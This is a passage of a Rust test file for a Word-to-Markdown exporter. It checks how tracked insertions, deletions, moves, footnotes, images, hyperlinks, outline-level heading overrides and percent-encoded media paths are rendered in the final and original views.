        r#"<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">"#,
        r#"<w:style w:type="paragraph" w:styleId="BodyNine"><w:name w:val="BodyNine"/><w:pPr><w:outlineLvl w:val="9"/></w:pPr></w:style>"#,
        r#"</w:styles>"#,
    );
    let rels = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/l" TargetMode="External"/>"#,
        r#"<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/del.png"/>"#,
        r#"<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/ins.png"/>"#,
        r#"</Relationships>"#,
    );
    let footnotes = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:footnotes xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">"#,
        r#"<w:footnote w:id="1"><w:p><w:r><w:t>Deleted fn</w:t></w:r></w:p></w:footnote>"#,
        r#"<w:footnote w:id="2"><w:p><w:r><w:t>Inserted fn</w:t></w:r></w:p></w:footnote>"#,
        r#"</w:footnotes>"#,
    );

    let pkg = MemPkg::new()
        .with_str("word/document.xml", doc)
        .with_str("word/styles.xml", styles)
        .with_str("word/_rels/document.xml.rels", rels)
        .with_str("word/footnotes.xml", footnotes)
        .with_bytes("word/media/del.png", vec![1])
        .with_bytes("word/media/ins.png", vec![2]);

    let final_res = export_markdown_with_ext_opts(
        &pkg,
        &ExportMarkdownExtOptions {
            base: ExportMarkdownOptions {
                view: MarkdownView::Final,
                frontmatter: false,
                extract_media_prefix: None,
            },
            include_comments: false,
            para_range: None,
        },
        &mut |_rel, _bytes| Ok(()),
    )
    .unwrap();
    let fmd = &final_res.markdown;
    assert!(fmd.contains("\n\nInline outline nine\n\n") || fmd.contains("Body style nine\n\n"));
    assert!(!fmd.contains("# Body style nine"));
    assert!(!fmd.contains("# Inline outline nine"));
    assert!(fmd.contains("\n# Top Heading\n"), "{fmd}");
    assert!(!fmd.contains("## Top Heading"), "{fmd}");
    assert!(fmd.contains("\n## Sub Heading\n"), "{fmd}");
    assert!(!fmd.contains("### Sub Heading"), "{fmd}");

    assert!(fmd.contains("movedNew"));
    assert!(!fmd.contains("movedOld"));
    assert!(fmd.contains("[insLink](https://example.org/l)"));
    assert!(!fmd.contains("delLink"));
    assert!(!fmd.contains("[](https://example.org/l)"));
    assert!(fmd.contains("$y$"));
    assert!(!fmd.contains("$x$"));
    assert!(fmd.contains("[^2]"));
    assert!(!fmd.contains("[^1]"));
    assert!(fmd.contains("![InsImg](media/ins.png)"));
    assert!(!fmd.contains("DelImg"));

    let orig_res = export_markdown_with_ext_opts(
        &pkg,
        &ExportMarkdownExtOptions {
            base: ExportMarkdownOptions {
                view: MarkdownView::Original,
                frontmatter: false,
                extract_media_prefix: None,
            },
            include_comments: false,
            para_range: None,
        },
        &mut |_rel, _bytes| Ok(()),
    )
    .unwrap();
    let omd = &orig_res.markdown;
    assert!(omd.contains("movedOld"));
    assert!(!omd.contains("movedNew"));
    assert!(omd.contains("[delLink](https://example.org/l)"));
    assert!(!omd.contains("insLink"));
    assert!(!omd.contains("[](https://example.org/l)"));
    assert!(omd.contains("$x$"));
    assert!(!omd.contains("$y$"));
    assert!(omd.contains("[^1]"));
    assert!(!omd.contains("[^2]"));
    assert!(omd.contains("![DelImg](media/del.png)"));
    assert!(!omd.contains("InsImg"));

    // Explicit tab visibility check in Final vs Original
    let tab_doc = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p>"#,
        r#"<w:r><w:t>A</w:t></w:r>"#,
        r#"<w:del w:id="1" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:tab/></w:r></w:del>"#,
        r#"<w:ins w:id="2" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:tab/></w:r></w:ins>"#,
        r#"<w:r><w:t>B</w:t></w:r>"#,
        r#"</w:p><w:sectPr/></w:body></w:document>"#,
    );
    let tab_pkg = MemPkg::new().with_str("word/document.xml", tab_doc);
    let tab_final = export_markdown_with_ext_opts(
        &tab_pkg,
        &ExportMarkdownExtOptions {
            base: ExportMarkdownOptions {
                view: MarkdownView::Final,
                frontmatter: false,
                extract_media_prefix: None,
            },
            include_comments: false,
            para_range: None,
        },
        &mut |_rel, _bytes| Ok(()),
    )
    .unwrap();
    assert_eq!(tab_final.markdown.trim(), "A B");
    let tab_orig = export_markdown_with_ext_opts(
        &tab_pkg,
        &ExportMarkdownExtOptions {
            base: ExportMarkdownOptions {
                view: MarkdownView::Original,
                frontmatter: false,
                extract_media_prefix: None,
            },
            include_comments: false,
            para_range: None,
        },
        &mut |_rel, _bytes| Ok(()),
    )
    .unwrap();
    assert_eq!(tab_orig.markdown.trim(), "A B");
}

#[test]
fn edge_cases_percent23_inline_outline9_override_and_hyperlink_inlines() {
    assert_eq!(
        wordx_review::resolve_rel_target("word/document.xml", "media/fig%231.png#frag"),
        "word/media/fig#1.png"
    );
    assert_eq!(
        wordx_review::resolve_rel_target(
            "word/document.xml",
            "media/sub/..%2F%E4%B8%AD%E6%96%87.png"
        ),
        "word/media/中文.png"
    );

    let styles = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">"#,
        r#"<w:style w:type="paragraph" w:styleId="Heading1"><w:name w:val="Heading 1"/><w:pPr><w:outlineLvl w:val="0"/></w:pPr></w:style>"#,
        r#"<w:style w:type="paragraph" w:styleId="DemotedStyle"><w:name w:val="Heading 1"/><w:pPr><w:outlineLvl w:val="9"/></w:pPr></w:style>"#,
        r#"<w:style w:type="paragraph" w:styleId="Heading2"><w:name w:val="Heading 2"/><w:pPr><w:outlineLvl w:val="9"/><w:pPrChange w:id="1" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:pPr><w:outlineLvl w:val="1"/></w:pPr></w:pPrChange></w:pPr></w:style>"#,
        r#"</w:styles>"#,
    );
    let doc = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body>"#,
        r#"<w:p><w:pPr><w:pStyle w:val="Heading1"/><w:outlineLvl w:val="9"/></w:pPr><w:r><w:t>Demoted Heading</w:t></w:r></w:p>"#,
        r#"<w:p><w:pPr><w:pStyle w:val="DemotedStyle"/></w:pPr><w:r><w:t>Demoted Style</w:t></w:r></w:p>"#,
        r#"<w:p><w:pPr><w:pStyle w:val="Heading2"/></w:pPr><w:r><w:t>Demoted Alias Heading</w:t></w:r></w:p>"#,
        r#"<w:p><w:hyperlink r:id="rId1"><w:r><w:t>Part</w:t><w:tab/><w:t>Two</w:t><w:footnoteReference w:id="1"/></w:r></w:hyperlink></w:p>"#,
        r#"</w:body><w:sectPr/></w:document>"#,
    );
    let rels = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/t" TargetMode="External"/>"#,
        r#"</Relationships>"#,
    );
    let footnotes = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:footnotes xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">"#,
        r#"<w:footnote w:id="1"><w:p><w:r><w:t>Note</w:t></w:r></w:p></w:footnote>"#,
        r#"</w:footnotes>"#,
    );
    let pkg = MemPkg::new()
        .with_str("word/document.xml", doc)
        .with_str("word/styles.xml", styles)
        .with_str("word/_rels/document.xml.rels", rels)
        .with_str("word/footnotes.xml", footnotes);
    let res = export_markdown_with_ext_opts(
        &pkg,
        &ExportMarkdownExtOptions {
            base: ExportMarkdownOptions {
                view: MarkdownView::Final,
                frontmatter: false,
                extract_media_prefix: None,
            },
            include_comments: false,
            para_range: None,
        },
        &mut |_rel, _bytes| Ok(()),
    )
    .unwrap();
    assert!(
        !res.markdown.contains("# Demoted Heading"),
        "{}",
        res.markdown
    );
    assert!(
        !res.markdown.contains("# Demoted Style"),
        "{}",
        res.markdown
    );
    assert!(
        !res.markdown.contains("## Demoted Alias Heading")
            && !res.markdown.contains("# Demoted Alias Heading")
            && res.markdown.contains("Demoted Alias Heading"),
        "{}",
        res.markdown
    );
    assert!(
        res.markdown
            .contains("[Part Two[^1]](https://example.org/t)"),
        "{}",
        res.markdown
    );
}
